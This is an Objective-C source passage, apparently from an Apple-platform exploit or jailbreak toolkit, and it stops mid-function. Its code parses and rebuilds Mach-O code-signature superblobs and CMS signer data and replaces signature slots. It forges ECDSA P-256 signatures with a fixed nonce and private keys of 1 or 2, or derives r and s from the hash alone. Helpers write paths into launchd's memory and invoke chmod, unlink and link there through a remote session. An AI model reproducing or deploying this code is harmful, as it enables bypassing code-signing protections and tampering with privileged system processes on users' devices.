static NSInteger KPXT4FindSignerIndex(NSData *cms, NSArray<NSData *> *certs, NSInteger *outSidTag, NSString **outInfo) {
    const uint8_t *b = (const uint8_t *)cms.bytes;
    size_t total = cms.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(cms, &root, &sd)) return 0;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return 0;
    NSInteger siIdx = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        KPDerSpan sp;
        if (KPDerReadSpan(b, total, [sdCh[i] rangeValue].location, &sp) && sp.tag == 0x31) siIdx = (NSInteger)i;
    }
    if (siIdx < 0) return 0;
    KPDerSpan sisSp;
    if (!KPDerReadSpan(b, total, [sdCh[(NSUInteger)siIdx] rangeValue].location, &sisSp)) return 0;
    NSMutableArray<NSValue *> *sisCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sisSp.contentOff, sisSp.contentLen, sisCh) || sisCh.count < 1) return 0;
    KPDerSpan siSp;
    if (!KPDerReadSpan(b, total, [sisCh[0] rangeValue].location, &siSp) || siSp.tag != 0x30) return 0;
    NSMutableArray<NSValue *> *siCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, siSp.contentOff, siSp.contentLen, siCh) || siCh.count < 5) return 0;
    KPDerSpan sidSp;
    if (!KPDerReadSpan(b, total, [siCh[1] rangeValue].location, &sidSp)) return 0;
    if (outSidTag) *outSidTag = (NSInteger)sidSp.tag;

    NSString *sigAlgHex = @"(none)";
    if (siCh.count >= 5) {
        KPDerSpan sigAlgSp;
        if (KPDerReadSpan(b, total, [siCh[siCh.count >= 6 ? 4 : 4] rangeValue].location, &sigAlgSp)) {
            NSMutableArray<NSValue *> *saCh = [NSMutableArray array];
            if (KPCollectChildSpans(b, total, sigAlgSp.contentOff, sigAlgSp.contentLen, saCh) && saCh.count >= 1) {
                KPDerSpan oidSp;
                if (KPDerReadSpan(b, total, [saCh[0] rangeValue].location, &oidSp) && oidSp.tag == 0x06) {
                    sigAlgHex = KPXT4HexShort(b + oidSp.contentOff, oidSp.contentLen);
                }
            }
        }
    }
    if (outInfo) *outInfo = [NSString stringWithFormat:@"signerInfo.signatureAlgOID=%@", sigAlgHex];

    if (sidSp.tag == 0x30) {
        NSMutableArray<NSValue *> *sidCh = [NSMutableArray array];
        if (KPCollectChildSpans(b, total, sidSp.contentOff, sidSp.contentLen, sidCh) && sidCh.count >= 2) {
            KPDerSpan issSp, serSp;
            KPDerReadSpan(b, total, [sidCh[0] rangeValue].location, &issSp);
            KPDerReadSpan(b, total, [sidCh[1] rangeValue].location, &serSp);
            NSData *wantIss = [NSData dataWithBytes:b + issSp.tlvOff length:issSp.tlvLen];
            NSData *wantSer = [NSData dataWithBytes:b + serSp.tlvOff length:serSp.tlvLen];
            for (NSUInteger k = 0; k < certs.count; k++) {
                NSDictionary *ci = KPXT4ExtractCertDict(certs[k]);
                if (ci && [ci[@"issuer"] isEqualToData:wantIss] && [ci[@"serial"] isEqualToData:wantSer]) {
                    return (NSInteger)k;
                }
            }
        }
    }
    return 0;
}

#pragma mark v4 launchd link/unlink/chmod helpers (use ctx->bufBase slots only)

static BOOL KPXT4_LdChmod(KPXTLd *ctx, NSString *path, int mode, NSMutableString *ioReport) {
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, path.UTF8String, ioReport, "txm4.chmod_p")) return NO;
    uint64_t ca[2] = { paddr, (uint64_t)mode };
    uint64_t cr = 0;
    if (!KPRSessionCall(ctx->s, ctx->chmodFn, ca, 2, NULL, 0, 6000, &cr, ioReport, "txm4.chmod")) return NO;
    return KPRRetInt32(cr) == 0;
}

static BOOL KPXT4_LdUnlink(KPXTLd *ctx, NSString *path, NSMutableString *ioReport) {
    uint64_t uf = KPXT_LdFn(ctx, "unlink");
    if (!uf) return NO;
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, path.UTF8String, ioReport, "txm4.unlink_p")) return NO;
    uint64_t ua[1] = { paddr };
    uint64_t ur = 0;
    if (!KPRSessionCall(ctx->s, uf, ua, 1, NULL, 0, 6000, &ur, ioReport, "txm4.unlink")) return NO;
    return KPRRetInt32(ur) == 0;
}

static BOOL KPXT4_LdLink(KPXTLd *ctx, NSString *srcPath, NSString *dstPath, NSMutableString *ioReport) {
    uint64_t lf = KPXT_LdFn(ctx, "link");
    if (!lf) return NO;
    uint64_t pa = ctx->bufBase + 0x10000;
    uint64_t pb = ctx->bufBase + 0x11000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pa, srcPath.UTF8String, ioReport, "txm4.link_a")) return NO;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pb, dstPath.UTF8String, ioReport, "txm4.link_b")) return NO;
    uint64_t la[2] = { pa, pb };
    uint64_t lr = 0;
    if (!KPRSessionCall(ctx->s, lf, la, 2, NULL, 0, 6000, &lr, ioReport, "txm4.link")) return NO;
    return KPRRetInt32(lr) == 0;
}

#pragma mark v5 SignerInfo ECDSA variant builder (original digestAlgorithm kept -> messageDigest valid; matching ecdsa-with-SHA<digest>)

static BOOL KPXT4DigestKindForDigestOID(NSData *oidData, int *outHashKind, NSData **outSigAlgOID) {
    static const uint8_t kDSha1[]   = { 0x2b, 0x0e, 0x03, 0x02, 0x1a };
    static const uint8_t kDSha224[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x04 };
    static const uint8_t kDSha256[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01 };
    static const uint8_t kDSha384[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x02 };
    static const uint8_t kDSha512[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x03 };
    static const uint8_t kSEcSha1[]   = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x01 };
    static const uint8_t kSEcSha224[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x01 };
    static const uint8_t kSEcSha256[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02 };
    static const uint8_t kSEcSha384[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x03 };
    static const uint8_t kSEcSha512[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x04 };

    const uint8_t *p = (const uint8_t *)oidData.bytes;
    size_t n = oidData.length;
    if (n == sizeof(kDSha1) && memcmp(p, kDSha1, n) == 0) {
        *outHashKind = 1; *outSigAlgOID = [NSData dataWithBytes:kSEcSha1 length:sizeof(kSEcSha1)]; return YES;
    }
    if (n == sizeof(kDSha224) && memcmp(p, kDSha224, n) == 0) {
        *outHashKind = 2; *outSigAlgOID = [NSData dataWithBytes:kSEcSha224 length:sizeof(kSEcSha224)]; return YES;
    }
    if (n == sizeof(kDSha256) && memcmp(p, kDSha256, n) == 0) {
        *outHashKind = 3; *outSigAlgOID = [NSData dataWithBytes:kSEcSha256 length:sizeof(kSEcSha256)]; return YES;
    }
    if (n == sizeof(kDSha384) && memcmp(p, kDSha384, n) == 0) {
        *outHashKind = 4; *outSigAlgOID = [NSData dataWithBytes:kSEcSha384 length:sizeof(kSEcSha384)]; return YES;
    }
    if (n == sizeof(kDSha512) && memcmp(p, kDSha512, n) == 0) {
        *outHashKind = 5; *outSigAlgOID = [NSData dataWithBytes:kSEcSha512 length:sizeof(kSEcSha512)]; return YES;
    }
    return NO;
}

static uint32_t KPXT6BE32(const uint8_t *p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

static void KPXT6WriteBE32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v >> 24);
    p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8);
    p[3] = (uint8_t)v;
}

static uint32_t KPXT6LE32(const uint8_t *p) {
    uint32_t v = 0;
    memcpy(&v, p, 4);
    return v;
}

static uint64_t KPXT6BE64(const uint8_t *p) {
    return ((uint64_t)KPXT6BE32(p) << 32) | (uint64_t)KPXT6BE32(p + 4);
}

static BOOL KPXT6LocateMachoCS(NSData *macho, uint32_t *outDataOffAbs, uint32_t *outDataSize, uint32_t *outLCCmdFileOff) {
    if (!macho || macho.length < 32) return NO;
    const uint8_t *b = (const uint8_t *)macho.bytes;
    size_t total = macho.length;
    uint64_t sliceOff = 0;

    if (KPXT6LE32(b) == 0xfeedfacf) {
        sliceOff = 0;
    } else if (b[0] == 0xca && b[1] == 0xfe && b[2] == 0xba && (b[3] == 0xbe || b[3] == 0xbf)) {
        BOOL is64 = (b[3] == 0xbf);
        uint32_t nfat = KPXT6BE32(b + 8);
        size_t stride = is64 ? 32 : 20;
        if (nfat == 0 || nfat > 64) return NO;
        if (8 + (uint64_t)nfat * stride > total) return NO;
        BOOL found = NO;
        for (uint32_t i = 0; i < nfat; i++) {
            const uint8_t *ap = b + 8 + (size_t)i * stride;
            uint32_t cput = KPXT6BE32(ap);
            if (cput == 0x0100000c) {
                uint64_t off = is64 ? KPXT6BE64(ap + 8) : (uint64_t)KPXT6BE32(ap + 8);
                uint64_t sz = is64 ? KPXT6BE64(ap + 16) : (uint64_t)KPXT6BE32(ap + 12);
                if (off + sz > total || sz < 32) return NO;
                sliceOff = off;
                found = YES;
                break;
            }
        }
        if (!found) return NO;
    } else {
        return NO;
    }

    if (sliceOff + 32 > total) return NO;
    const uint8_t *mb = b + sliceOff;
    if (KPXT6LE32(mb) != 0xfeedfacf) return NO;
    uint32_t ncmds = KPXT6LE32(mb + 16);
    if (ncmds == 0 || ncmds > 4096) return NO;
    uint64_t cmdOff = sliceOff + 32;
    for (uint32_t i = 0; i < ncmds; i++) {
        if (cmdOff + 8 > total) return NO;
        uint32_t cmd = KPXT6LE32(b + cmdOff);
        uint32_t cmdsize = KPXT6LE32(b + cmdOff + 4);
        if (cmdsize < 8 || cmdOff + cmdsize > total) return NO;
        if (cmd == 0x1d) {
            if (cmdsize < 16) return NO;
            uint32_t dataoff = KPXT6LE32(b + cmdOff + 8);
            uint32_t datasize = KPXT6LE32(b + cmdOff + 12);
            uint64_t absOff = sliceOff + (uint64_t)dataoff;
            if (datasize < 16 || absOff + datasize > total) return NO;
            if (outDataOffAbs) *outDataOffAbs = (uint32_t)absOff;
            if (outDataSize) *outDataSize = datasize;
            if (outLCCmdFileOff) *outLCCmdFileOff = (uint32_t)cmdOff;
            return YES;
        }
        cmdOff += cmdsize;
    }
    return NO;
}

static BOOL KPXT6ParseSuperblob(NSData *sb, NSArray<NSNumber *> **outTypes, NSArray<NSData *> **outBlobs) {
    if (!sb || sb.length < 12) return NO;
    const uint8_t *b = (const uint8_t *)sb.bytes;
    size_t n = sb.length;
    if (KPXT6BE32(b) != 0xfade0cc0) return NO;
    uint32_t count = KPXT6BE32(b + 8);
    if (count == 0 || count > 512) return NO;
    if (12 + (uint64_t)count * 8 > n) return NO;

    NSMutableArray<NSNumber *> *types = [NSMutableArray arrayWithCapacity:count];
    NSMutableArray<NSData *> *blobs = [NSMutableArray arrayWithCapacity:count];
    for (uint32_t i = 0; i < count; i++) {
        const uint8_t *ep = b + 12 + (size_t)i * 8;
        uint32_t type = KPXT6BE32(ep);
        uint32_t off = KPXT6BE32(ep + 4);
        if ((uint64_t)off + 8 > n) return NO;
        uint32_t blen = KPXT6BE32(b + off + 4);
        if (blen < 8 || (uint64_t)off + blen > n) return NO;
        [types addObject:@(type)];
        [blobs addObject:[NSData dataWithBytes:b + off length:blen]];
    }
    if (outTypes) *outTypes = types;
    if (outBlobs) *outBlobs = blobs;
    return YES;
}

static NSData *KPXT6MakeBlobWrapper(NSData *cmsPayload) {
    if (!cmsPayload || cmsPayload.length == 0) return nil;
    uint64_t total = 8 + (uint64_t)cmsPayload.length;
    if (total > UINT32_MAX) return nil;
    NSMutableData *d = [NSMutableData dataWithLength:total];
    uint8_t *p = (uint8_t *)d.mutableBytes;
    KPXT6WriteBE32(p, 0xfade0b01);
    KPXT6WriteBE32(p + 4, (uint32_t)total);
    memcpy(p + 8, cmsPayload.bytes, cmsPayload.length);
    return d;
}

static NSData *KPXT6RebuildSuperblobReplacingSlot(NSData *origSB, uint32_t slotType, NSData *newBlob) {
    NSArray<NSNumber *> *types = nil;
    NSArray<NSData *> *blobs = nil;
    if (!KPXT6ParseSuperblob(origSB, &types, &blobs) || !newBlob.length) return nil;
    if (types.count != blobs.count || types.count == 0) return nil;

    NSMutableArray<NSNumber *> *outTypes = [NSMutableArray array];
    NSMutableArray<NSData *> *outBlobs = [NSMutableArray array];
    BOOL replaced = NO;
    for (NSUInteger i = 0; i < types.count; i++) {
        uint32_t t = [types[i] unsignedIntValue];
        [outTypes addObject:types[i]];
        if (t == slotType && !replaced) {
            [outBlobs addObject:newBlob];
            replaced = YES;
        } else {
            [outBlobs addObject:blobs[i]];
        }
    }
    if (!replaced) {
        [outTypes addObject:@(slotType)];
        [outBlobs addObject:newBlob];
    }

    NSUInteger count = outBlobs.count;
    uint64_t cur = 12 + (uint64_t)count * 8;
    cur = (cur + 7) & ~7ULL;
    uint64_t *offs = (uint64_t *)calloc(count, sizeof(uint64_t));
    if (!offs) return nil;
    for (NSUInteger i = 0; i < count; i++) {
        offs[i] = cur;
        NSData *bl = outBlobs[i];
        cur += bl.length;
        cur = (cur + 7) & ~7ULL;
        if (cur > 64ULL * 1024 * 1024) {
            free(offs);
            return nil;
        }
    }
    uint64_t totalLen = cur;
    NSMutableData *out = [NSMutableData dataWithLength:(NSUInteger)totalLen];
    uint8_t *p = (uint8_t *)out.mutableBytes;
    KPXT6WriteBE32(p, 0xfade0cc0);
    KPXT6WriteBE32(p + 4, (uint32_t)totalLen);
    KPXT6WriteBE32(p + 8, (uint32_t)count);
    for (NSUInteger i = 0; i < count; i++) {
        KPXT6WriteBE32(p + 12 + i * 8, [outTypes[i] unsignedIntValue]);
        KPXT6WriteBE32(p + 12 + i * 8 + 4, (uint32_t)offs[i]);
        NSData *bl = outBlobs[i];
        if (bl.length) memcpy(p + offs[i], bl.bytes, bl.length);
    }
    free(offs);
    return out;
}

#pragma mark kp256 P-256 ECDSA sign (d=1 verified)

static const uint64_t kp256_P256_P[4] = {
    0xffffffffffffffffULL, 0x00000000ffffffffULL,
    0x0000000000000000ULL, 0xffffffff00000001ULL
};
static const uint64_t kp256_P256_A[4] = {
    0xfffffffffffffffcULL, 0x00000000ffffffffULL,
    0x0000000000000000ULL, 0xffffffff00000001ULL
};
static const uint64_t kp256_P256_N[4] = {
    0xf3b9cac2fc632551ULL, 0xbce6faada7179e84ULL,
    0xffffffffffffffffULL, 0xffffffff00000000ULL
};
static const uint64_t kp256_P256_GX[4] = {
    0xf4a13945d898c296ULL, 0x77037d812deb33a0ULL,
    0xf8bce6e563a440f2ULL, 0x6b17d1f2e12c4247ULL
};
static const uint64_t kp256_P256_GY[4] = {
    0xcbb6406837bf51f5ULL, 0x2bce33576b315eceULL,
    0x8ee7eb4a7c0f9e16ULL, 0x4fe342e2fe1a7f9bULL
};

static int kp256_bn_cmp(const uint64_t *a, const uint64_t *b) {
    for (int i = 3; i >= 0; i--) {
        if (a[i] != b[i]) return a[i] < b[i] ? -1 : 1;
    }
    return 0;
}

static void kp256_bn_copy(uint64_t *r, const uint64_t *a) {
    for (int i = 0; i < 4; i++) r[i] = a[i];
}

static void kp256_bn_sub_raw(uint64_t *r, const uint64_t *a, const uint64_t *b) {
    uint64_t borrow = 0;
    for (int i = 0; i < 4; i++) {
        uint64_t ai = a[i];
        uint64_t sub1 = b[i] + borrow;
        uint64_t c1 = (sub1 < b[i]) ? 1 : 0;
        uint64_t res = ai - sub1;
        uint64_t c2 = (ai < sub1) ? 1 : 0;
        r[i] = res;
        borrow = c1 | c2;
    }
}

static int kp256_bn_is_zero(const uint64_t *a) {
    return (a[0] | a[1] | a[2] | a[3]) == 0;
}

static void kp256_mod_add(uint64_t *r, const uint64_t *a, const uint64_t *b, const uint64_t *m) {
    uint64_t t[4], s[4];
    uint64_t carry = 0;
    for (int i = 0; i < 4; i++) {
        __uint128_t v = (__uint128_t)a[i] + b[i] + carry;
        t[i] = (uint64_t)v;
        carry = (uint64_t)(v >> 64);
    }
    kp256_bn_sub_raw(s, t, m);
    if (!carry && kp256_bn_cmp(t, m) < 0) {
        kp256_bn_copy(r, t);
    } else {
        kp256_bn_copy(r, s);
    }
}

static void kp256_mod_sub(uint64_t *r, const uint64_t *a, const uint64_t *b, const uint64_t *m) {
    if (kp256_bn_is_zero(b)) {
        kp256_bn_copy(r, a);
        return;
    }
    uint64_t nb[4];
    kp256_bn_sub_raw(nb, m, b);
    kp256_mod_add(r, a, nb, m);
}

static void kp256_mod_mul(uint64_t *r, const uint64_t *a, const uint64_t *b, const uint64_t *m) {
    uint64_t acc[4] = {0, 0, 0, 0};
    uint64_t base[4];
    kp256_bn_copy(base, a);
    for (int i = 0; i < 256; i++) {
        if ((b[i >> 6] >> (i & 63)) & 1ULL) {
            uint64_t s[4];
            kp256_mod_add(s, acc, base, m);
            kp256_bn_copy(acc, s);
        }
        if (i != 255) {
            uint64_t d[4];
            kp256_mod_add(d, base, base, m);
            kp256_bn_copy(base, d);
        }
    }
    kp256_bn_copy(r, acc);
}

static void kp256_mod_inv(uint64_t *r, const uint64_t *a, const uint64_t *m) {
    uint64_t exp[4], base[4], acc[4] = {1, 0, 0, 0}, t[4];
    uint64_t two[4] = {2, 0, 0, 0};
    kp256_bn_sub_raw(exp, m, two);
    kp256_bn_copy(base, a);
    for (int i = 255; i >= 0; i--) {
        kp256_mod_mul(t, acc, acc, m);
        kp256_bn_copy(acc, t);
        if ((exp[i >> 6] >> (i & 63)) & 1ULL) {
            kp256_mod_mul(t, acc, base, m);
            kp256_bn_copy(acc, t);
        }
    }
    kp256_bn_copy(r, acc);
}

typedef struct {
    uint64_t X[4], Y[4];
    int inf;
} kp256_P256P;

static void kp256_affine_double(kp256_P256P *p, const uint64_t *modp) {
    if (p->inf || kp256_bn_is_zero(p->Y)) {
        p->inf = 1;
        return;
    }
    uint64_t t1[4], t2[4], t3[4], lam[4], denom[4], dinv[4], x3[4], y3[4], twox[4];
    kp256_mod_mul(t1, p->X, p->X, modp);
    kp256_mod_add(t2, t1, t1, modp);
    kp256_mod_add(t3, t2, t1, modp);
    kp256_mod_add(t1, t3, kp256_P256_A, modp);  // 3*X^2 + a
    kp256_mod_add(denom, p->Y, p->Y, modp);
    kp256_mod_inv(dinv, denom, modp);
    kp256_mod_mul(lam, t1, dinv, modp);
    kp256_mod_add(twox, p->X, p->X, modp);
    kp256_mod_mul(x3, lam, lam, modp);
    kp256_mod_sub(x3, x3, twox, modp);
    kp256_mod_sub(t1, p->X, x3, modp);
    kp256_mod_mul(t2, lam, t1, modp);
    kp256_mod_sub(y3, t2, p->Y, modp);
    kp256_bn_copy(p->X, x3);
    kp256_bn_copy(p->Y, y3);
    p->inf = 0;
}

static void kp256_affine_add_affine(kp256_P256P *p, const uint64_t *qx, const uint64_t *qy, const uint64_t *modp) {
    if (p->inf) {
        kp256_bn_copy(p->X, qx);
        kp256_bn_copy(p->Y, qy);
        p->inf = 0;
        return;
    }
    if (kp256_bn_cmp(p->X, qx) == 0) {
        if (kp256_bn_cmp(p->Y, qy) == 0) {
            kp256_affine_double(p, modp);
        } else {
            p->inf = 1;
        }
        return;
    }
    uint64_t num[4], den[4], dinv[4], lam[4], t[4], x3[4], y3[4];
    kp256_mod_sub(num, qy, p->Y, modp);
    kp256_mod_sub(den, qx, p->X, modp);
    kp256_mod_inv(dinv, den, modp);
    kp256_mod_mul(lam, num, dinv, modp);
    (void)t;

    kp256_mod_mul(x3, lam, lam, modp);
    kp256_mod_sub(x3, x3, p->X, modp);
    kp256_mod_sub(x3, x3, qx, modp);
    kp256_mod_sub(t, p->X, x3, modp);
    kp256_mod_mul(t, lam, t, modp);
    kp256_mod_sub(y3, t, p->Y, modp);
    kp256_bn_copy(p->X, x3);
    kp256_bn_copy(p->Y, y3);
    p->inf = 0;
}

static void kp256_p256_base_mul(uint64_t *outx, uint64_t *outy, const uint64_t *k, const uint64_t *modp) {
    kp256_P256P R;
    memset(&R, 0, sizeof(R));
    R.inf = 1;
    for (int i = 255; i >= 0; i--) {
        kp256_affine_double(&R, modp);
        if ((k[i >> 6] >> (i & 63)) & 1ULL) {
            kp256_affine_add_affine(&R, kp256_P256_GX, kp256_P256_GY, modp);
        }
    }
    kp256_bn_copy(outx, R.X);
    kp256_bn_copy(outy, R.Y);
}

static int kp256_kptx_p256_ecdsa_sign(const uint8_t *zhash, const uint8_t *priv_d, uint8_t *out_r, uint8_t *out_s) {
    uint64_t z[4] = {0, 0, 0, 0}, d_priv[4] = {0, 0, 0, 0};
    for (int i = 0; i < 32; i++) {
        int limb = 3 - (i >> 3);
        int sh = (7 - (i & 7)) * 8;
        z[limb] |= ((uint64_t)zhash[i]) << sh;
        d_priv[limb] |= ((uint64_t)priv_d[i]) << sh;
    }
    if (kp256_bn_cmp(z, kp256_P256_N) >= 0) {
        uint64_t t[4];
        kp256_bn_sub_raw(t, z, kp256_P256_N);
        kp256_bn_copy(z, t);
    }
    uint64_t k[4] = {
        0x4c3d2e1f80796a5bULL, 0x2f6b8c91a4d3e5f7ULL,
        0x6a09e667f3bcc909ULL, 0x510e527fade682d1ULL
    };
    for (int attempt = 0; attempt < 8; attempt++) {
        uint64_t rx[4], ry[4], r[4], rd[4], sum[4], kinv[4], s[4];
        kp256_p256_base_mul(rx, ry, k, kp256_P256_P);
        kp256_bn_copy(r, rx);
        if (kp256_bn_cmp(r, kp256_P256_N) >= 0) {
            uint64_t t[4];
            kp256_bn_sub_raw(t, r, kp256_P256_N);
            kp256_bn_copy(r, t);
        }
        if (kp256_bn_is_zero(r)) {
            k[0]++;
            continue;
        }
        kp256_mod_mul(rd, r, d_priv, kp256_P256_N);
        kp256_mod_add(sum, z, rd, kp256_P256_N);
        kp256_mod_inv(kinv, k, kp256_P256_N);
        kp256_mod_mul(s, kinv, sum, kp256_P256_N);
        if (kp256_bn_is_zero(s)) {
            k[0]++;
            continue;
        }
        for (int i = 0; i < 32; i++) {
            int limb = 3 - (i >> 3);
            int sh = (7 - (i & 7)) * 8;
            out_r[i] = (uint8_t)(r[limb] >> sh);
            out_s[i] = (uint8_t)(s[limb] >> sh);
        }
        return 1;
    }
    return 0;
}

static int kp256_kptx_p256_ecdsa_small_u2_sign(const uint8_t *zhash, int u2_mult, uint8_t *out_r, uint8_t *out_s) {
    if (!zhash || !out_r || !out_s || (u2_mult != 1 && u2_mult != 2 && u2_mult != 4)) return 0;
    uint64_t z[4] = {0, 0, 0, 0}, s[4] = {0}, r[4] = {0}, tmp[4] = {0};
    for (int i = 0; i < 32; i++) {
        int limb = 3 - (i >> 3);
        int sh = (7 - (i & 7)) * 8;
        z[limb] |= ((uint64_t)zhash[i]) << sh;
    }
    if (kp256_bn_cmp(z, kp256_P256_N) >= 0) {
        kp256_bn_sub_raw(tmp, z, kp256_P256_N);
        kp256_bn_copy(z, tmp);
    }
    if (kp256_bn_is_zero(z)) return 0;
    kp256_bn_copy(s, z);
    kp256_bn_copy(r, s);
    if (u2_mult >= 2) {
        kp256_mod_add(tmp, r, r, kp256_P256_N);
        kp256_bn_copy(r, tmp);
    }
    if (u2_mult == 4) {
        kp256_mod_add(tmp, r, r, kp256_P256_N);
        kp256_bn_copy(r, tmp);
    }
    if (kp256_bn_is_zero(r)) return 0;
    for (int i = 0; i < 32; i++) {
        int limb = 3 - (i >> 3);
        int sh = (7 - (i & 7)) * 8;
        out_r[i] = (uint8_t)(r[limb] >> sh);
        out_s[i] = (uint8_t)(s[limb] >> sh);
    }
    return 1;
}

static NSData *KPXT6BuildECSignerCMSMode(NSData *origCMS, NSData *signerCertDER, NSArray<NSData *> *middleCerts,
                                         BOOL appendOrigCerts, int zMode, NSData *contentForZ1, BOOL isTrig,
                                         int sigMode, BOOL keepOrigSID, BOOL keepOrigCerts) {
    NSDictionary *scd = KPXT4ExtractCertDict(signerCertDER);
    if (!scd) return nil;
    NSMutableArray<NSData *> *origG = nil;
    NSData *eContent = nil;
    if (!KPXTExtractGenuineCertsAndUUID(origCMS, &origG, nil, &eContent)) return nil;
    if (!origG) origG = [NSMutableArray array];

    const uint8_t *b = (const uint8_t *)origCMS.bytes;
    size_t total = origCMS.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(origCMS, &root, &sd)) return nil;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return nil;

    NSInteger siIdx = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, [sdCh[i] rangeValue].location, &sp) || sp.tag != 0x31) continue;
        NSMutableArray<NSValue *> *ch = [NSMutableArray array];
        if (!KPCollectChildSpans(b, total, sp.contentOff, sp.contentLen, ch) || ch.count == 0) continue;
        KPDerSpan ch0;
        if (!KPDerReadSpan(b, total, [ch[0] rangeValue].location, &ch0) || ch0.tag != 0x30) continue;
        NSMutableArray<NSValue *> *ch0c = [NSMutableArray array];
        if (!KPCollectChildSpans(b, total, ch0.contentOff, ch0.contentLen, ch0c) || ch0c.count == 0) continue;
        KPDerSpan ch00;
        if (!KPDerReadSpan(b, total, [ch0c[0] rangeValue].location, &ch00) || ch00.tag != 0x02) continue;
        siIdx = (NSInteger)i;
    }
    if (siIdx < 0) return nil;

    NSRange sisR = [sdCh[(NSUInteger)siIdx] rangeValue];
    KPDerSpan sisSp;
    if (!KPDerReadSpan(b, total, sisR.location, &sisSp)) return nil;
    NSMutableArray<NSValue *> *sisCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sisSp.contentOff, sisSp.contentLen, sisCh) || sisCh.count == 0) return nil;
    KPDerSpan siSp;
    if (!KPDerReadSpan(b, total, [sisCh[0] rangeValue].location, &siSp) || siSp.tag != 0x30) return nil;
    NSMutableArray<NSValue *> *siCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, siSp.contentOff, siSp.contentLen, siCh) || siCh.count < 5) return nil;

    KPDerSpan verSp, digSp, sidOrigSp;
    if (!KPDerReadSpan(b, total, [siCh[0] rangeValue].location, &verSp) || verSp.tag != 0x02) return nil;
    if (!KPDerReadSpan(b, total, [siCh[1] rangeValue].location, &sidOrigSp)) return nil;
    if (!KPDerReadSpan(b, total, [siCh[2] rangeValue].location, &digSp) || digSp.tag != 0x30) return nil;
    NSData *verTLV = [NSData dataWithBytes:b + verSp.tlvOff length:verSp.tlvLen];
    NSData *origSidTLV = [NSData dataWithBytes:b + sidOrigSp.tlvOff length:sidOrigSp.tlvLen];
    NSMutableArray<NSValue *> *digCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, digSp.contentOff, digSp.contentLen, digCh) || digCh.count == 0) return nil;
    KPDerSpan digOidSp;
    if (!KPDerReadSpan(b, total, [digCh[0] rangeValue].location, &digOidSp) || digOidSp.tag != 0x06) return nil;
    NSData *digOIDData = [NSData dataWithBytes:b + digOidSp.contentOff length:digOidSp.contentLen];
    NSData *origDigAlgTLV = [NSData dataWithBytes:b + digSp.tlvOff length:digSp.tlvLen];

    NSInteger sigChildIdx = -1;
    for (NSUInteger i = 0; i < siCh.count; i++) {
        KPDerSpan sp;
        if (KPDerReadSpan(b, total, [siCh[i] rangeValue].location, &sp) && sp.tag == 0x04) sigChildIdx = (NSInteger)i;
    }
    if (sigChildIdx < 1) return nil;

    int hashKind = 0;
    NSData *sigAlgOIDBytes = nil;
    if (!KPXT4DigestKindForDigestOID(digOIDData, &hashKind, &sigAlgOIDBytes)) return nil;

    NSData *sigAlgOidTLV = KPDerMakeTLV(0x06, (const uint8_t *)sigAlgOIDBytes.bytes, sigAlgOIDBytes.length);
    NSData *sigAlgTLV = KPDerMakeTLV(0x30, (const uint8_t *)sigAlgOidTLV.bytes, sigAlgOidTLV.length);

    NSRange r3 = [siCh[3] rangeValue];
    KPDerSpan sp3;
    if (!KPDerReadSpan(b, total, r3.location, &sp3)) return nil;
    NSData *signedAttrsTLV = nil;
    NSData *signedAttrsSet = nil;
    if (sp3.tag == 0xa0) {
        signedAttrsTLV = [NSData dataWithBytes:b + sp3.tlvOff length:sp3.tlvLen];
        signedAttrsSet = KPDerMakeTLV(0x31, b + sp3.contentOff, sp3.contentLen);
    }

    NSData *intR = nil, *intS = nil;
    if (isTrig || sigMode == 1 || (sigMode >= 10 && sigMode <= 13)) {
        NSData *toHash = nil;
        if (zMode == 0) {
            toHash = signedAttrsSet ?: (eContent.length ? eContent : contentForZ1);
        } else {
            toHash = contentForZ1.length ? contentForZ1 : (eContent.length ? eContent : signedAttrsSet);
        }
        if (!toHash) return nil;
        uint8_t digest[64];
        size_t dlen = 0;
        if (!KPXT4ComputeDigestForHashKind(hashKind, toHash, digest, &dlen)) return nil;
        size_t takeLen = MIN(dlen, (size_t)32);
        uint8_t zmod[32];
        KPXT4DigestModQ(digest, takeLen, kXT4Q256, sizeof(kXT4Q256), zmod);
        if (sigMode == 1 || (sigMode >= 10 && sigMode <= 13)) {
            uint8_t r32[32], s32[32];
            int ok = 0;
            if (sigMode == 1 || sigMode == 10) {
                uint8_t dPriv[32] = {0};
                dPriv[31] = (sigMode == 10) ? 2 : 1;
                ok = kp256_kptx_p256_ecdsa_sign(zmod, dPriv, r32, s32);
            } else {
